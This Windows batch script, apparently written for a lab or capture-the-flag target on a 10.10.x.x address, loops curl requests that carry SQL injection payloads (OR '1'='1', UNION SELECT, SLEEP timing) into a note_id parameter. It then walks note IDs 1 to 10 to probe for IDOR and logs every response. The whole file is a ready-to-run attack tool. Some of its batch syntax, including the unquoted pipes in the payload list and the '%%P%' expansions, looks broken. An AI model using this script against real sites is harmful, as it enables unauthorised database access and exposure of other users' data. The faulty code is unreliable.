@echo off
setlocal enabledelayedexpansion

:: Target URL
set URL=http://10.10.214.170/note.php?note_id=

:: Output File
set OUTPUT=sql_results.txt

:: SQL Injection Payloads
set PAYLOADS=1' --|1' OR '1'='1' --|1' UNION SELECT null,null,null --|1' AND SLEEP(5) --|1' AND 1=2 --

:: Clear output file
echo Running SQL Injection Tests... > %OUTPUT%

:: Loop through payloads
for %%P in (%PAYLOADS%) do (
    echo Testing: %URL%%%P%
    curl -s "%URL%%%P%" >> %OUTPUT%
    echo. >> %OUTPUT%
)

:: IDOR Testing - Checking accessible notes
echo Checking for IDOR vulnerability... >> %OUTPUT%
for /L %%I in (1,1,10) do (
    echo Trying ID: %%I
    curl -s "%URL%%%I" >> %OUTPUT%
    echo. >> %OUTPUT%
)

echo Tests complete. Check %OUTPUT%
